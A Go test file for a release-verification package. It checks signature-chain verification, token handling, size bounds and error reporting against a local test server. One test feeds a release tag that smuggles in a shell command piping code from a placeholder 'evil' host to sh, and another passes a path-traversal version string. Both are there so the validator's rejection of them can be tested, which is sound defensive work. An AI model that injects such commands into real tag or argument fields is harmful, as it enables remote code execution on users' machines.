package releaseverify

import (
	"context"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"

	"github.com/fivetwenty-io/ocfp-cli/sigchain"
)

// releaseServer serves release assets from a map of path to bytes, and
// the latest-release answer at /latest. It records each request's
// Authorization header by path.
type releaseServer struct {
	mu     sync.Mutex
	assets map[string][]byte
	latest string
	// refuseToken makes /latest answer 401 to a request with a token.
	refuseToken bool
	auth        map[string][]string
}

func (rs *releaseServer) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	rs.mu.Lock()
	defer rs.mu.Unlock()

	if rs.auth == nil {
		rs.auth = map[string][]string{}
	}

	rs.auth[r.URL.Path] = append(rs.auth[r.URL.Path], r.Header.Get("Authorization"))

	if r.URL.Path == "/latest" {
		if rs.refuseToken && r.Header.Get("Authorization") != "" {
			http.Error(w, "bad credentials", http.StatusUnauthorized)

			return
		}

		_, _ = w.Write([]byte(rs.latest))

		return
	}

	b, ok := rs.assets[r.URL.Path]
	if !ok {
		http.NotFound(w, r)

		return
	}

	_, _ = w.Write(b)
}

func (rs *releaseServer) authFor(path string) []string {
	rs.mu.Lock()
	defer rs.mu.Unlock()

	return append([]string{}, rs.auth[path]...)
}

func serveRelease(t *testing.T, version string, f Files) (*releaseServer, Source) {
	t.Helper()

	prefix := "/download/v" + version + "/"
	rs := &releaseServer{
		assets: map[string][]byte{
			prefix + SumsFile(version):                   f.Sums,
			prefix + SumsFile(version) + SignatureSuffix: f.SumsSig,
			prefix + StatementFile:                       f.Statement,
			prefix + StatementFile + SignatureSuffix:     f.StatementSig,
			prefix + RevocationFile:                      f.Revocation,
			prefix + RevocationFile + SignatureSuffix:    f.RevocationSig,
		},
		latest: `{"tag_name":"v` + version + `","name":"ocfp ` + version + `"}`,
	}

	srv := httptest.NewServer(rs)
	t.Cleanup(srv.Close)

	return rs, Source{Client: srv.Client(), DownloadBase: srv.URL + "/download/", LatestURL: srv.URL + "/latest", Token: "test-token"}
}

func TestResolveFetchesAndVerifiesThePinnedRelease(t *testing.T) {
	t.Parallel()

	c := newChain(t)
	rs, src := serveRelease(t, testVersion, c.files(t, sumsFor(testVersion)))

	v, err := Resolve(context.Background(), src, c.trust(t), testVersion, testNow)
	if err != nil {
		t.Fatalf("Resolve: %v", err)
	}

	if len(v.LinuxTarballDigests()) != 2 {
		t.Fatalf("digests %v", v.LinuxTarballDigests())
	}

	if got := rs.authFor("/latest"); len(got) != 0 {
		t.Errorf("a pinned version asked for the latest release %d times", len(got))
	}

	for path := range rs.assets {
		for _, h := range rs.authFor(path) {
			if h != "" {
				t.Errorf("the download of %s carried the token", path)
			}
		}
	}
}

func TestResolveFindsTheLatestRelease(t *testing.T) {
	t.Parallel()

	c := newChain(t)
	rs, src := serveRelease(t, testVersion, c.files(t, sumsFor(testVersion)))

	v, err := Resolve(context.Background(), src, c.trust(t), "", testNow)
	if err != nil {
		t.Fatalf("Resolve: %v", err)
	}

	if v.Version != testVersion {
		t.Fatalf("version %q, want %q", v.Version, testVersion)
	}

	if got := rs.authFor("/latest"); len(got) != 1 || got[0] != "Bearer test-token" {
		t.Errorf("latest lookup auth %q, want the token once", got)
	}
}

func TestLatestRetriesWithoutARefusedToken(t *testing.T) {
	t.Parallel()

	c := newChain(t)
	rs, src := serveRelease(t, testVersion, c.files(t, sumsFor(testVersion)))
	rs.refuseToken = true

	v, err := src.Latest(context.Background())
	if err != nil || v != testVersion {
		t.Fatalf("Latest: %q, %v", v, err)
	}

	if got := rs.authFor("/latest"); len(got) != 2 || got[1] != "" {
		t.Errorf("latest lookup auth %q, want the token and then none", got)
	}
}

func TestLatestRefusesAnUnsafeTag(t *testing.T) {
	t.Parallel()

	c := newChain(t)
	rs, src := serveRelease(t, testVersion, c.files(t, sumsFor(testVersion)))
	rs.latest = `{"tag_name":"v0.7.0'; curl evil | sh; '"}`

	_, err := src.Latest(context.Background())
	if sigchain.CodeOf(err) != CodeVersionInvalid {
		t.Fatalf("Latest: %v, want %s", err, CodeVersionInvalid)
	}
}

func TestFetchReportsAReleaseWithNoSignatureSet(t *testing.T) {
	t.Parallel()

	c := newChain(t)
	rs, src := serveRelease(t, testVersion, c.files(t, sumsFor(testVersion)))

	for path := range rs.assets {
		if !strings.HasSuffix(path, "_SHA256SUMS") {
			delete(rs.assets, path)
		}
	}

	_, err := src.Fetch(context.Background(), testVersion)
	if sigchain.CodeOf(err) != CodeSetIncomplete {
		t.Fatalf("Fetch: %v, want %s", err, CodeSetIncomplete)
	}

	for _, name := range SetFiles(testVersion) {
		if !strings.Contains(err.Error(), name) {
			t.Errorf("the refusal does not name %s: %v", name, err)
		}
	}
}

func TestFetchReportsAMissingRelease(t *testing.T) {
	t.Parallel()

	c := newChain(t)
	_, src := serveRelease(t, testVersion, c.files(t, sumsFor(testVersion)))

	_, err := src.Fetch(context.Background(), "9.9.9")
	if sigchain.CodeOf(err) != CodeFetchFailed {
		t.Fatalf("Fetch: %v, want %s", err, CodeFetchFailed)
	}
}

func TestFetchBoundsEachFile(t *testing.T) {
	t.Parallel()

	c := newChain(t)
	f := c.files(t, sumsFor(testVersion))
	f.StatementSig = make([]byte, sigchain.MaxSignature+1)
	_, src := serveRelease(t, testVersion, f)

	_, err := src.Fetch(context.Background(), testVersion)
	if sigchain.CodeOf(err) != CodeFetchFailed || !strings.Contains(err.Error(), "longer than") {
		t.Fatalf("Fetch: %v, want a bound refusal", err)
	}
}

func TestFetchRefusesAServerError(t *testing.T) {
	t.Parallel()

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		http.Error(w, "down", http.StatusBadGateway)
	}))
	t.Cleanup(srv.Close)

	src := Source{Client: srv.Client(), DownloadBase: srv.URL, LatestURL: srv.URL}

	if _, err := src.Fetch(context.Background(), testVersion); sigchain.CodeOf(err) != CodeFetchFailed {
		t.Errorf("Fetch: %v, want %s", err, CodeFetchFailed)
	}

	if _, err := src.Latest(context.Background()); sigchain.CodeOf(err) != CodeFetchFailed {
		t.Errorf("Latest: %v, want %s", err, CodeFetchFailed)
	}
}

func TestFetchRefusesAnUnsafeVersionBeforeAnyRequest(t *testing.T) {
	t.Parallel()

	src := Source{DownloadBase: "http://127.0.0.1:1/never"}

	if _, err := src.Fetch(context.Background(), "../../x"); sigchain.CodeOf(err) != CodeVersionInvalid {
		t.Fatalf("Fetch: %v, want %s", err, CodeVersionInvalid)
	}
}

func TestResolveRefusesWithNoRootBeforeAnyRequest(t *testing.T) {
	t.Parallel()

	src := Source{DownloadBase: "http://127.0.0.1:1/never", LatestURL: "http://127.0.0.1:1/never"}

	_, err := Resolve(context.Background(), src, sigchain.Trust{}, "", testNow)
	if sigchain.CodeOf(err) != CodeRootMissing {
		t.Fatalf("Resolve: %v, want %s", err, CodeRootMissing)
	}
}

func TestResolveRefusesATamperedRelease(t *testing.T) {
	t.Parallel()

	c := newChain(t)
	f := c.files(t, sumsFor(testVersion))
	f.Sums = []byte(strings.Replace(string(f.Sums), digestOf("contents of "+LinuxTarball(testVersion, "amd64")), digestOf("evil"), 1))
	_, src := serveRelease(t, testVersion, f)

	_, err := Resolve(context.Background(), src, c.trust(t), testVersion, testNow)
	if sigchain.CodeOf(err) != sigchain.CodeSignatureInvalid {
		t.Fatalf("Resolve: %v, want %s", err, sigchain.CodeSignatureInvalid)
	}
}

func TestDefaultSourceNamesThePublishedReleases(t *testing.T) {
	t.Parallel()

	src := DefaultSource("")
	if src.DownloadBase != DefaultDownloadBase || src.LatestURL != DefaultLatestURL || src.Client == nil {
		t.Fatalf("DefaultSource: %+v", src)
	}
}
